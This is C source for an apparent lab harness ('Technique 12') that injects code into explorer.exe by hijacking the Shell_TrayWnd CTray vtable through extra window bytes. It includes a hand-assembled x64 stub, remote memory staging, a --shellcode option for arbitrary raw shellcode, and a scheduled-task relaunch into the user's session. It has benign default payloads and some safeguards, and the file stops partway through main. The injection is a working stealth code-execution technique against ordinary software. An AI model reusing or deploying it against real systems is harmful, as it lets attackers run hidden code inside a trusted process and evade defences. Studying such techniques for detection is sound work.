/*
 * Technique 12: Extra Window Bytes - CTray vtable hijack (Shell_TrayWnd)
 *
 *   FindWindow("Shell_TrayWnd", NULL) -> GetWindowThreadProcessId
 *   OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |
 *               PROCESS_QUERY_INFORMATION | SYNCHRONIZE)
 *   GetWindowLongPtr(hwnd, 0) -> original CTray object pointer
 *   ReadProcessMemory: object body and first three vtable entries
 *       (AddRef, Release, WndProc)
 *   VirtualAllocEx + WriteProcessMemory:
 *       - RX staged page with a message-filtering wrapper stub + payload
 *       - RW page with a copied CTray object, a new 3-entry vtable whose
 *         AddRef/Release are copied from the original and whose WndProc is
 *         the wrapper stub, plus a completion-marker state word
 *   SetWindowLongPtr(hwnd, 0, new_object) swaps the window's extra bytes
 *   PostMessage(hwnd, WM_CLOSE, 0, 0) triggers the hijacked vtable WndProc.
 *   The stub executes the payload once for WM_CLOSE, writes a completion
 *   marker, returns 0, and forwards all other messages to the original CTray
 *   WndProc. The injector restores the original extra-bytes pointer, waits a
 *   short settle window, verifies the payload side effect, and frees the
 *   staged buffers while confirming explorer is still alive.
 *
 * No CreateRemoteThread, APC, thread context hijack, or target module patching
 * is used.  The original CTray object and its read-only vtable are never
 * modified; only extra window bytes index 0 is temporarily swapped and then
 * restored.
 *
 * Test harness options:
 *   --pid <pid>           target an existing process (must own Shell_TrayWnd)
 *   --payload <name>      embedded payload: print_message (default), create_temp_file
 *   --shellcode <file>    inject raw shellcode from a file instead of an embedded payload
 *   --victim-wait <ms>    lifetime for internal --victim helper (default 20000)
 *   --timeout <ms>        wait for payload execution marker (default 5000)
 *   --keep-victim         accepted for CLI compatibility; explorer is never terminated
 *   --no-relocate         internal: do not relaunch into explorer's session
 *   --victim              internal compatibility mode: sleep for --victim-wait and exit
 */

#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <stdint.h>
#include <stddef.h>

#include "embedded_shellcodes.h"

#define DEFAULT_VICTIM_WAIT_MS 20000
#define DEFAULT_TIMEOUT_MS      5000
#define SETTLE_MS               250
#define POLL_MS                 10

#define TRIGGER_MESSAGE         WM_CLOSE
#define TRIGGER_MESSAGE_NAME    "WM_CLOSE"

#define CODE_PAGE_SIZE          0x1000u
#define DATA_PAGE_SIZE          0x1000u
#define OBJECT_COPY_MAX         0x100u
#define VTABLE_OFFSET           0x100u
#define STATE_OFFSET            0x200u
#define PAYLOAD_OFFSET          0x100u

#define STATE_IDLE              0u
#define STATE_RUNNING           1u
#define STATE_DONE              2u

typedef struct {
    const char    *name;
    const BYTE    *data;
    DWORD          size;
} Payload;

static const Payload EMBEDDED_PAYLOADS[] = {
    { "print_message",    embed_print_message,    embed_print_message_len    },
    { "create_temp_file", embed_create_temp_file, embed_create_temp_file_len },
    { "exit_error",       embed_exit_error,       embed_exit_error_len       },
};

static const char *g_prog = "app.exe";

static void usage(void)
{
    fprintf(stderr,
        "usage: %s [--pid PID] [--payload print_message|create_temp_file]\n"
        "       %*s [--shellcode FILE] [--victim-wait MS] [--timeout MS]\n"
        "       %*s [--keep-victim] [--victim]\n"
        "\n"
        "mechanism:\n"
        "  Extra Window Bytes / CTray vtable hijack against Shell_TrayWnd.\n"
        "  Read Shell_TrayWnd extra bytes index 0 (CTray*), copy the CTray object\n"
        "  and its vtable AddRef/Release entries to a new remote allocation, and\n"
        "  replace WndProc with a stub that filters WM_CLOSE, runs the payload once,\n"
        "  writes a completion marker, and forwards other messages to the original\n"
        "  CTray WndProc. Swap the extra-bytes pointer, PostMessage(WM_CLOSE),\n"
        "  wait for the marker, then restore the original CTray pointer. No remote\n"
        "  thread, APC, or target module patch is used.\n"
        "preconditions:\n"
        "  Target must be explorer.exe on an interactive desktop session with a\n"
        "  live Shell_TrayWnd window whose extra bytes index 0 holds a CTray\n"
        "  object (vtable[0]=AddRef, vtable[1]=Release, vtable[2]=WndProc). The\n"
        "  injector must run in the same window station/desktop as explorer with\n"
        "  PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |\n"
        "  PROCESS_QUERY_INFORMATION | SYNCHRONIZE. When launched from a\n"
        "  non-interactive lab session (e.g. SSH session 0), app.exe relocates\n"
        "  itself into the logged-on user's interactive session via a temporary\n"
        "  scheduled task, relays output, and removes the task. exit_error is\n"
        "  refused because it would terminate explorer.\n"
        "payloads:\n"
        "  print_message (default)  completion marker observed (explorer has no\n"
        "                           inherited stdout to verify the message text)\n"
        "  create_temp_file         completion marker + %%TEMP%%\\<explorer pid>.txt\n"
        "  --shellcode FILE         arbitrary returning raw shellcode\n",
        g_prog, (int)strlen(g_prog), "",
        (int)strlen(g_prog), "");
}

static int run_victim(DWORD wait_ms)
{
    DWORD start = GetTickCount();
    for (;;) {
        DWORD elapsed = GetTickCount() - start;
        if (elapsed >= wait_ms) {
            break;
        }
        Sleep(wait_ms - elapsed);
    }
    return 0;
}

static BYTE *read_file(const char *path, DWORD *size_out)
{
    FILE *f;
    long len;
    BYTE *buf;

    f = fopen(path, "rb");
    if (!f) {
        fprintf(stderr, "[-] cannot open shellcode file '%s'\n", path);
        return NULL;
    }
    if (fseek(f, 0, SEEK_END) != 0) {
        fclose(f);
        fprintf(stderr, "[-] fseek failed on '%s'\n", path);
        return NULL;
    }
    len = ftell(f);
    if (len <= 0) {
        fclose(f);
        fprintf(stderr, "[-] shellcode file '%s' is empty or unreadable\n", path);
        return NULL;
    }
    rewind(f);
    buf = (BYTE *)malloc((size_t)len);
    if (!buf) {
        fclose(f);
        fprintf(stderr, "[-] out of memory reading '%s'\n", path);
        return NULL;
    }
    if (fread(buf, 1, (size_t)len, f) != (size_t)len) {
        fclose(f);
        free(buf);
        fprintf(stderr, "[-] short read on '%s'\n", path);
        return NULL;
    }
    fclose(f);
    *size_out = (DWORD)len;
    return buf;
}

static uint64_t qword_at(const BYTE *p)
{
    uint64_t v;
    memcpy(&v, p, sizeof(v));
    return v;
}

static void put_bytes(BYTE *b, size_t *n, const void *p, size_t len)
{
    memcpy(b + *n, p, len);
    *n += len;
}

static void put_byte(BYTE *b, size_t *n, BYTE v)
{
    b[(*n)++] = v;
}

static void put_u64(BYTE *b, size_t *n, uint64_t v)
{
    memcpy(b + *n, &v, sizeof(v));
    *n += sizeof(v);
}

/* Build the remote window-procedure wrapper stub.
 *
 * Signature at the call site is CTray::WndProc(this, hwnd, msg, wParam, lParam):
 *   RCX = this (new object), RDX = hwnd, R8D = msg, R9 = wParam,
 *   [rsp+0x28] = lParam (5th argument).
 *
 * For msg == WM_CLOSE and state == IDLE: set state=RUNNING, align stack, call
 * payload, set state=DONE, return 0.
 * Otherwise: forward the original arguments to the original CTray WndProc with
 * the original CTray object as `this` and return its result.
 */
static size_t build_stub(BYTE *b, uint64_t state_addr, uint64_t payload_addr,
                         uint64_t orig_this, uint64_t orig_wndproc)
{
    size_t n = 0;
    size_t j1, j2, ret0;
    BYTE cmp_msg[] = { 0x41, 0x83, 0xF8, 0x10 };          /* cmp r8d, WM_CLOSE */
    BYTE cmp_state[] = { 0x83, 0x38, 0x00 };               /* cmp dword [rax], 0 */
    BYTE set_running[] = { 0xC7, 0x00, 0x01, 0x00, 0x00, 0x00 };
    BYTE set_done[] = { 0xC7, 0x00, 0x02, 0x00, 0x00, 0x00 };
    BYTE call_seq[] = { 0x48, 0x83, 0xEC, 0x28,            /* sub rsp, 0x28 */
                        0xFF, 0xD0,                        /* call rax */
                        0x48, 0x83, 0xC4, 0x28 };          /* add rsp, 0x28 */
    BYTE ret_zero[] = { 0x31, 0xC0, 0xC3 };                /* xor eax, eax; ret */
    BYTE mov_rax[] = { 0x48, 0xB8 };                       /* mov rax, imm64 */
    BYTE mov_rcx[] = { 0x48, 0xB9 };                       /* mov rcx, imm64 */
    BYTE forward[] = { 0x4C, 0x8B, 0x54, 0x24, 0x28,       /* mov r10, [rsp+0x28] */
                       0x48, 0x83, 0xEC, 0x28,             /* sub rsp, 0x28 */
                       0x4C, 0x89, 0x54, 0x24, 0x20 };     /* mov [rsp+0x20], r10 */
    BYTE forward_tail[] = { 0xFF, 0xD0,                    /* call rax */
                            0x48, 0x83, 0xC4, 0x28,        /* add rsp, 0x28 */
                            0xC3 };                        /* ret */

    put_bytes(b, &n, cmp_msg, sizeof(cmp_msg));
    put_byte(b, &n, 0x75);                                  /* jne ret0 */
    j1 = n;
    put_byte(b, &n, 0);

    put_bytes(b, &n, mov_rax, sizeof(mov_rax));
    put_u64(b, &n, state_addr);
    put_bytes(b, &n, cmp_state, sizeof(cmp_state));
    put_byte(b, &n, 0x75);                                  /* jne ret0 */
    j2 = n;
    put_byte(b, &n, 0);

    put_bytes(b, &n, set_running, sizeof(set_running));
    put_bytes(b, &n, mov_rax, sizeof(mov_rax));
    put_u64(b, &n, payload_addr);
    put_bytes(b, &n, call_seq, sizeof(call_seq));
    put_bytes(b, &n, mov_rax, sizeof(mov_rax));
    put_u64(b, &n, state_addr);
    put_bytes(b, &n, set_done, sizeof(set_done));
    put_bytes(b, &n, ret_zero, sizeof(ret_zero));

    ret0 = n;
    b[j1] = (BYTE)(ret0 - (j1 + 1));
    b[j2] = (BYTE)(ret0 - (j2 + 1));

    put_bytes(b, &n, forward, sizeof(forward));
    put_bytes(b, &n, mov_rcx, sizeof(mov_rcx));
    put_u64(b, &n, orig_this);
    put_bytes(b, &n, mov_rax, sizeof(mov_rax));
    put_u64(b, &n, orig_wndproc);
    put_bytes(b, &n, forward_tail, sizeof(forward_tail));

    return n;
}

typedef struct {
    DWORD pid;
    HWND  hwnd;
} FIND_WINDOW_CTX;

static BOOL CALLBACK find_tray_proc(HWND hwnd, LPARAM lp)
{
    FIND_WINDOW_CTX *ctx = (FIND_WINDOW_CTX *)lp;
    WCHAR cls[64];
    DWORD pid = 0;

    if (GetClassNameW(hwnd, cls, (int)(sizeof(cls) / sizeof(cls[0]))) == 0) {
        return TRUE;
    }
    if (wcscmp(cls, L"Shell_TrayWnd") != 0) {
        return TRUE;
    }
    GetWindowThreadProcessId(hwnd, &pid);
    if (ctx->pid != 0 && pid != ctx->pid) {
        return TRUE;
    }
    ctx->hwnd = hwnd;
    return FALSE;
}

static HWND find_tray_window(DWORD target_pid)
{
    FIND_WINDOW_CTX ctx;
    if (target_pid == 0) {
        return FindWindowW(L"Shell_TrayWnd", NULL);
    }
    ctx.pid = target_pid;
    ctx.hwnd = NULL;
    EnumWindows(find_tray_proc, (LPARAM)&ctx);
    return ctx.hwnd;
}

static BOOL find_explorer_session(DWORD *out_pid, DWORD *out_session)
{
    HANDLE snap;
    PROCESSENTRY32W pe;
    DWORD self_sid = 0;
    DWORD fallback_pid = 0, fallback_sid = 0;

    ProcessIdToSessionId(GetCurrentProcessId(), &self_sid);
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        return FALSE;
    }
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            DWORD sid = 0;
            if (_wcsicmp(pe.szExeFile, L"explorer.exe") != 0) {
                continue;
            }
            if (!ProcessIdToSessionId(pe.th32ProcessID, &sid)) {
                continue;
            }
            if (sid != self_sid && sid != 0) {
                *out_pid = pe.th32ProcessID;
                *out_session = sid;
                CloseHandle(snap);
                return TRUE;
            }
            if (fallback_pid == 0 && sid != self_sid) {
                fallback_pid = pe.th32ProcessID;
                fallback_sid = sid;
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    if (fallback_pid != 0) {
        *out_pid = fallback_pid;
        *out_session = fallback_sid;
        return TRUE;
    }
    return FALSE;
}

static BOOL ansi_to_wide(const char *s, WCHAR *out, size_t cap)
{
    if (cap == 0) {
        return FALSE;
    }
    return MultiByteToWideChar(CP_ACP, 0, s, -1, out, (int)cap) > 0;
}

static void append_wstr(WCHAR *buf, size_t cap, size_t *len, const WCHAR *s)
{
    while (*s && *len + 1 < cap) {
        buf[(*len)++] = *s++;
    }
    buf[*len] = 0;
}

static void append_quoted_arg(WCHAR *buf, size_t cap, size_t *len, const char *arg)
{
    WCHAR warg[2048];
    WCHAR ch;
    BOOL need_quotes = FALSE;
    size_t i;
    size_t bs = 0;

    if (!ansi_to_wide(arg, warg, sizeof(warg) / sizeof(warg[0]))) {
        return;
    }
    if (warg[0] == 0) {
        need_quotes = TRUE;
    }
    for (i = 0; warg[i]; i++) {
        if (warg[i] == L' ' || warg[i] == L'\t' || warg[i] == L'"') {
            need_quotes = TRUE;
            break;
        }
    }
    append_wstr(buf, cap, len, L" ");
    if (!need_quotes) {
        append_wstr(buf, cap, len, warg);
        return;
    }
    append_wstr(buf, cap, len, L"\"");
    for (i = 0; warg[i]; i++) {
        ch = warg[i];
        if (ch == L'\\') {
            bs++;
        } else if (ch == L'"') {
            size_t k;
            for (k = 0; k < bs * 2 + 1; k++) {
                append_wstr(buf, cap, len, L"\\");
            }
            append_wstr(buf, cap, len, L"\"");
            bs = 0;
        } else {
            while (bs > 0) {
                append_wstr(buf, cap, len, L"\\");
                bs--;
            }
            WCHAR one[2];
            one[0] = ch;
            one[1] = 0;
            append_wstr(buf, cap, len, one);
        }
    }
    while (bs > 0) {
        append_wstr(buf, cap, len, L"\\\\");
        bs--;
    }
    append_wstr(buf, cap, len, L"\"");
}

static BOOL read_wide_file(const WCHAR *path, char *buf, size_t cap, DWORD *size_out)
{
    HANDLE h = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    DWORD got = 0;
    if (h == INVALID_HANDLE_VALUE) {
        return FALSE;
    }
    if (!ReadFile(h, buf, (DWORD)(cap - 1), &got, NULL)) {
        CloseHandle(h);
        return FALSE;
    }
    CloseHandle(h);
    buf[got] = 0;
    *size_out = got;
    return TRUE;
}

static void relay_file(const WCHAR *path, FILE *dst)
{
    char buf[4096];
    HANDLE h = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        return;
    }
    for (;;) {
        DWORD chunk = 0;
        if (!ReadFile(h, buf, sizeof(buf), &chunk, NULL) || chunk == 0) {
            break;
        }
        fwrite(buf, 1, chunk, dst);
    }
    fflush(dst);
    CloseHandle(h);
}

static BOOL run_quiet_command(const WCHAR *cmdline, DWORD *exit_code)
{
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    HANDLE nul_in, nul_out;
    WCHAR cmd[2048];
    BOOL ok;
    DWORD wait_res;

    nul_in = CreateFileW(L"NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                         NULL, OPEN_EXISTING, 0, NULL);
    nul_out = CreateFileW(L"NUL", GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                          NULL, OPEN_EXISTING, 0, NULL);
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    if (nul_in != INVALID_HANDLE_VALUE && nul_out != INVALID_HANDLE_VALUE) {
        si.dwFlags = STARTF_USESTDHANDLES;
        si.hStdInput = nul_in;
        si.hStdOutput = nul_out;
        si.hStdError = nul_out;
    }
    ZeroMemory(&pi, sizeof(pi));
    if (wcslen(cmdline) + 1 > sizeof(cmd) / sizeof(cmd[0])) {
        if (nul_in != INVALID_HANDLE_VALUE) CloseHandle(nul_in);
        if (nul_out != INVALID_HANDLE_VALUE) CloseHandle(nul_out);
        return FALSE;
    }
    wcscpy(cmd, cmdline);

    ok = CreateProcessW(NULL, cmd, NULL, NULL, TRUE, CREATE_NO_WINDOW,
                        NULL, NULL, &si, &pi);
    if (nul_in != INVALID_HANDLE_VALUE) CloseHandle(nul_in);
    if (nul_out != INVALID_HANDLE_VALUE) CloseHandle(nul_out);
    if (!ok) {
        return FALSE;
    }
    wait_res = WaitForSingleObject(pi.hProcess, 15000);
    if (wait_res == WAIT_TIMEOUT) {
        TerminateProcess(pi.hProcess, 1);
        *exit_code = 1;
    } else if (!GetExitCodeProcess(pi.hProcess, exit_code)) {
        *exit_code = 1;
    }
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return wait_res != WAIT_TIMEOUT;
}

/* Lab harness convenience: SSH/OpenSSH sessions run in session 0, while the
 * interactive explorer/Shell_TrayWnd lives in the logged-on user's session.
 * Create a temporary interactive scheduled task (current user, /IT) that runs
 * this same executable with --no-relocate, redirect output to temp files, and
 * relay its stdout/stderr/exit code back to the original process. */
static int relocate_to_interactive_session(int argc, char **argv, DWORD timeout_ms)
{
    WCHAR exe[MAX_PATH];
    WCHAR cwd[MAX_PATH];
    WCHAR temp_dir[MAX_PATH + 1];
    WCHAR tag[64];
    WCHAR bat[MAX_PATH + 96];
    WCHAR out_path[MAX_PATH + 96];
    WCHAR err_path[MAX_PATH + 96];
    WCHAR done_path[MAX_PATH + 96];
    WCHAR task[128];
    WCHAR user[256];
    WCHAR child_args[4096];
    WCHAR content[8192];
    WCHAR cmd[2048];
    char content_ansi[8192];
    size_t len = 0, clen = 0;
    DWORD user_len = sizeof(user) / sizeof(user[0]);
    DWORD exit_code = 1;
    DWORD total_wait;
    DWORD start;
    DWORD done_size = 0;
    char done_buf[64];
    int child_rc = 1;
    BOOL task_created = FALSE;

    if (GetModuleFileNameW(NULL, exe, MAX_PATH) == 0) {
        fprintf(stderr, "[-] GetModuleFileNameW failed (error %lu)\n", GetLastError());
        return 1;
    }
    if (GetCurrentDirectoryW(MAX_PATH, cwd) == 0) {
        cwd[0] = 0;
    }
    if (GetTempPathW(MAX_PATH, temp_dir) == 0) {
        fprintf(stderr, "[-] GetTempPathW failed (error %lu)\n", GetLastError());
        return 1;
    }
    if (!GetUserNameW(user, &user_len)) {
        wcscpy(user, L"");
    }

    swprintf(tag, sizeof(tag) / sizeof(tag[0]), L"procinj12_%lu_%lu",
             (unsigned long)GetCurrentProcessId(), (unsigned long)GetTickCount());
    swprintf(task, sizeof(task) / sizeof(task[0]), L"%ls", tag);
    swprintf(bat, sizeof(bat) / sizeof(bat[0]), L"%ls%ls.cmd", temp_dir, tag);
    swprintf(out_path, sizeof(out_path) / sizeof(out_path[0]), L"%ls%ls.out", temp_dir, tag);
    swprintf(err_path, sizeof(err_path) / sizeof(err_path[0]), L"%ls%ls.err", temp_dir, tag);
    swprintf(done_path, sizeof(done_path) / sizeof(done_path[0]), L"%ls%ls.done", temp_dir, tag);

    child_args[0] = 0;
    for (int i = 1; i < argc; i++) {
        append_quoted_arg(child_args, sizeof(child_args) / sizeof(child_args[0]),
                          &clen, argv[i]);
    }
    append_wstr(child_args, sizeof(child_args) / sizeof(child_args[0]), &clen,
                L" --no-relocate");

    content[0] = 0;
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len, L"@echo off\r\n");
    if (cwd[0] != 0) {
        append_wstr(content, sizeof(content) / sizeof(content[0]), &len, L"cd /d \"");
        append_wstr(content, sizeof(content) / sizeof(content[0]), &len, cwd);
        append_wstr(content, sizeof(content) / sizeof(content[0]), &len, L"\"\r\n");
    }
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len, L"\"");
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len, exe);
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len, L"\"");
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len, child_args);
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len, L" > \"");
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len, out_path);
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len, L"\" 2> \"");
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len, err_path);
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len, L"\"\r\n");
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len,
                L"echo %ERRORLEVEL% > \"");
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len, done_path);
    append_wstr(content, sizeof(content) / sizeof(content[0]), &len, L"\"\r\n");

    if (WideCharToMultiByte(CP_ACP, 0, content, -1, content_ansi,
                            sizeof(content_ansi), NULL, NULL) == 0) {
        fprintf(stderr, "[-] failed to encode relocation batch file\n");
        return 1;
    }
    {
        HANDLE hb = CreateFileW(bat, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                                FILE_ATTRIBUTE_NORMAL, NULL);
        DWORD wrote = 0;
        if (hb == INVALID_HANDLE_VALUE) {
            fprintf(stderr, "[-] cannot create relocation batch file (error %lu)\n",
                    GetLastError());
            return 1;
        }
        if (!WriteFile(hb, content_ansi, (DWORD)strlen(content_ansi), &wrote, NULL)) {
            CloseHandle(hb);
            DeleteFileW(bat);
            fprintf(stderr, "[-] cannot write relocation batch file (error %lu)\n",
                    GetLastError());
            return 1;
        }
        CloseHandle(hb);
    }

    swprintf(cmd, sizeof(cmd) / sizeof(cmd[0]),
             L"schtasks.exe /Create /TN \"%ls\" /TR \"cmd.exe /c \\\"%ls\\\"\" "
             L"/SC ONCE /ST 00:00 /RU \"%ls\" /IT /F",
             task, bat, user);
    if (!run_quiet_command(cmd, &exit_code) || exit_code != 0) {
        fprintf(stderr, "[-] failed to create interactive session task (code %lu)\n",
                (unsigned long)exit_code);
        DeleteFileW(bat);
        return 1;
    }
    task_created = TRUE;

    swprintf(cmd, sizeof(cmd) / sizeof(cmd[0]),
             L"schtasks.exe /Run /TN \"%ls\"", task);
    if (!run_quiet_command(cmd, &exit_code) || exit_code != 0) {
        fprintf(stderr, "[-] failed to run interactive session task (code %lu)\n",
                (unsigned long)exit_code);
        goto cleanup;
    }

    total_wait = timeout_ms + 15000;
    if (total_wait < 15000) {
        total_wait = 15000;
    }
    start = GetTickCount();
    while (GetTickCount() - start < total_wait) {
        if (GetFileAttributesW(done_path) != INVALID_FILE_ATTRIBUTES &&
            read_wide_file(done_path, done_buf, sizeof(done_buf), &done_size) &&
            done_size > 0) {
            child_rc = atoi(done_buf);
            break;
        }
        Sleep(100);
    }
    if (GetTickCount() - start >= total_wait) {
        fprintf(stderr, "[-] timed out waiting for relocated process in interactive session\n");
        child_rc = 1;
    }

    relay_file(out_path, stdout);
    relay_file(err_path, stderr);

cleanup:
    if (task_created) {
        swprintf(cmd, sizeof(cmd) / sizeof(cmd[0]),
                 L"schtasks.exe /Delete /TN \"%ls\" /F", task);
        run_quiet_command(cmd, &exit_code);
    }
    DeleteFileW(bat);
    DeleteFileW(out_path);
    DeleteFileW(err_path);
    DeleteFileW(done_path);
    return child_rc;
}

int main(int argc, char **argv)
{
    DWORD target_pid = 0;
    DWORD victim_wait = DEFAULT_VICTIM_WAIT_MS;
    DWORD timeout_ms = DEFAULT_TIMEOUT_MS;
    const char *payload_name = "print_message";
    const char *shellcode_path = NULL;
    int keep_victim = 0;
    int victim_mode = 0;
    int no_relocate = 0;

    const BYTE *sc = NULL;
    DWORD sc_size = 0;
    const char *sc_source = NULL;
    int sc_owned = 0;
    const char *result_check = NULL;

    HWND hwnd = NULL;
    DWORD window_pid = 0;
    DWORD window_tid = 0;
    HANDLE h_proc = NULL;

    LONG_PTR orig_ctray = 0;
    uint64_t orig_vtable = 0;
    uint64_t orig_entries[3];
    BYTE orig_obj[OBJECT_COPY_MAX];
    DWORD object_copy_size = 0;
    SIZE_T rd = 0;
    SIZE_T wr = 0;

    LPVOID remote_code = NULL;
    LPVOID remote_data = NULL;
    DWORD old_protect = 0;
    uint64_t code_addr = 0;
    uint64_t data_addr = 0;
    BYTE stub[PAYLOAD_OFFSET];
    size_t stub_len = 0;
    BYTE code_buf[CODE_PAGE_SIZE];
    BYTE data_buf[DATA_PAGE_SIZE];

    BOOL swapped = FALSE;
    BOOL leave_remote = FALSE;
    BOOL process_exited = FALSE;
    DWORD state = STATE_IDLE;
    DWORD start_ms = 0;
    DWORD elapsed_ms = 0;
    LONG_PTR set_prev = 0;
    LONG_PTR restore_prev = 0;
    int rc = 1;
    int i;

    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--victim") == 0) {
            victim_mode = 1;
        } else if (strcmp(argv[i], "--victim-wait") == 0 && i + 1 < argc) {
            victim_wait = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--pid") == 0 && i + 1 < argc) {
            target_pid = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--payload") == 0 && i + 1 < argc) {
            payload_name = argv[++i];
        } else if (strcmp(argv[i], "--shellcode") == 0 && i + 1 < argc) {
            shellcode_path = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout_ms = (DWORD)strtoul(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--keep-victim") == 0) {
            keep_victim = 1;
        } else if (strcmp(argv[i], "--no-relocate") == 0) {
            no_relocate = 1;
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage();
            return 0;
        } else {
            fprintf(stderr, "[-] unknown or incomplete option: %s\n", argv[i]);
            usage();
            return 2;
        }
    }

    if (victim_mode) {
        return run_victim(victim_wait);
    }

    setvbuf(stdout, NULL, _IONBF, 0);

    /* Refuse the only payload that would kill explorer/target desktop. */
    if (shellcode_path == NULL && strcmp(payload_name, "exit_error") == 0) {
        fprintf(stderr, "[-] refusing --payload exit_error: technique 12 targets explorer.exe and must never terminate it\n");
        return 2;
    }

    /* Basic payload validation before relocation so bad options fail fast. */
    if (shellcode_path == NULL) {
        int found_payload = 0;
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                found_payload = 1;
                break;
            }
        }
        if (!found_payload) {
            fprintf(stderr, "[-] unknown embedded payload '%s' (try print_message, create_temp_file)\n",
                    payload_name);
            return 2;
        }
    }

    /* If we cannot see Shell_TrayWnd because we are in a non-interactive lab
     * session, relaunch this exe inside explorer's desktop session. */
    if (!no_relocate) {
        DWORD self_sid = 0;
        BOOL relocate = FALSE;
        ProcessIdToSessionId(GetCurrentProcessId(), &self_sid);
        if (target_pid != 0) {
            DWORD target_sid = 0;
            if (ProcessIdToSessionId(target_pid, &target_sid) &&
                target_sid != self_sid) {
                relocate = TRUE;
            }
        } else if (FindWindowW(L"Shell_TrayWnd", NULL) == NULL) {
            DWORD explorer_pid = 0, explorer_sid = 0;
            if (find_explorer_session(&explorer_pid, &explorer_sid) &&
                explorer_sid != self_sid) {
                relocate = TRUE;
            }
        }
        if (relocate) {
            return relocate_to_interactive_session(argc, argv, timeout_ms);
        }
    }

    printf("[*] Technique 12: Extra Window Bytes (CTray vtable hijack)\n");

    /* Resolve the payload. */
    if (shellcode_path != NULL) {
        BYTE *file_buf = read_file(shellcode_path, &sc_size);
        if (!file_buf) {
            return 1;
        }
        sc = file_buf;
        sc_owned = 1;
        sc_source = shellcode_path;
        result_check = NULL;
    } else {
        for (i = 0; i < (int)(sizeof(EMBEDDED_PAYLOADS) / sizeof(EMBEDDED_PAYLOADS[0])); i++) {
            if (strcmp(payload_name, EMBEDDED_PAYLOADS[i].name) == 0) {
                sc = EMBEDDED_PAYLOADS[i].data;
                sc_size = EMBEDDED_PAYLOADS[i].size;
                sc_source = EMBEDDED_PAYLOADS[i].name;
                result_check = EMBEDDED_PAYLOADS[i].name;
                break;
            }
        }
    }
    if (!sc || sc_size == 0) {
        fprintf(stderr, "[-] no payload resolved\n");
        goto cleanup;
    }
    if ((uint64_t)PAYLOAD_OFFSET + sc_size > CODE_PAGE_SIZE) {
        fprintf(stderr, "[-] payload too large for staged page (%lu bytes, max %lu)\n",
                (unsigned long)sc_size,
                (unsigned long)(CODE_PAGE_SIZE - PAYLOAD_OFFSET));
        goto cleanup;
    }
    printf("[+] payload: %s (%lu bytes)\n", sc_source, (unsigned long)sc_size);

    /* 1. Find Shell_TrayWnd and its owning process. */
    hwnd = find_tray_window(target_pid);
    if (!hwnd) {
        fprintf(stderr, "[-] Shell_TrayWnd not found%s (error %lu)\n",
                target_pid ? " for requested --pid" : "",
                GetLastError());
        fprintf(stderr, "[-] precondition missing: target must be interactive explorer.exe with Shell_TrayWnd\n");
        goto cleanup;
    }
    window_tid = GetWindowThreadProcessId(hwnd, &window_pid);
    if (target_pid != 0 && window_pid != target_pid) {
        fprintf(stderr, "[-] Shell_TrayWnd belongs to pid %lu, not requested pid %lu\n",
                (unsigned long)window_pid, (unsigned long)target_pid);
        goto cleanup;
    }
    target_pid = window_pid;
    printf("[+] Shell_TrayWnd: hwnd=0x%p pid=%lu tid=%lu\n",
           (void *)hwnd, (unsigned long)window_pid, (unsigned long)window_tid);

    /* 2. Open explorer. */
    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                         PROCESS_VM_READ | PROCESS_QUERY_INFORMATION |
                         SYNCHRONIZE,
                         FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (pid=%lu)\n", (unsigned long)target_pid);

    /* 3. Read extra bytes index 0 -> original CTray object and vtable. */
    SetLastError(0);
    orig_ctray = GetWindowLongPtrW(hwnd, 0);
    if (orig_ctray == 0) {
        fprintf(stderr, "[-] GetWindowLongPtrW(Shell_TrayWnd, 0) returned NULL (error %lu)\n",
                GetLastError());
        fprintf(stderr, "[-] precondition missing: extra window bytes index 0 has no CTray pointer\n");
        goto cleanup;
    }
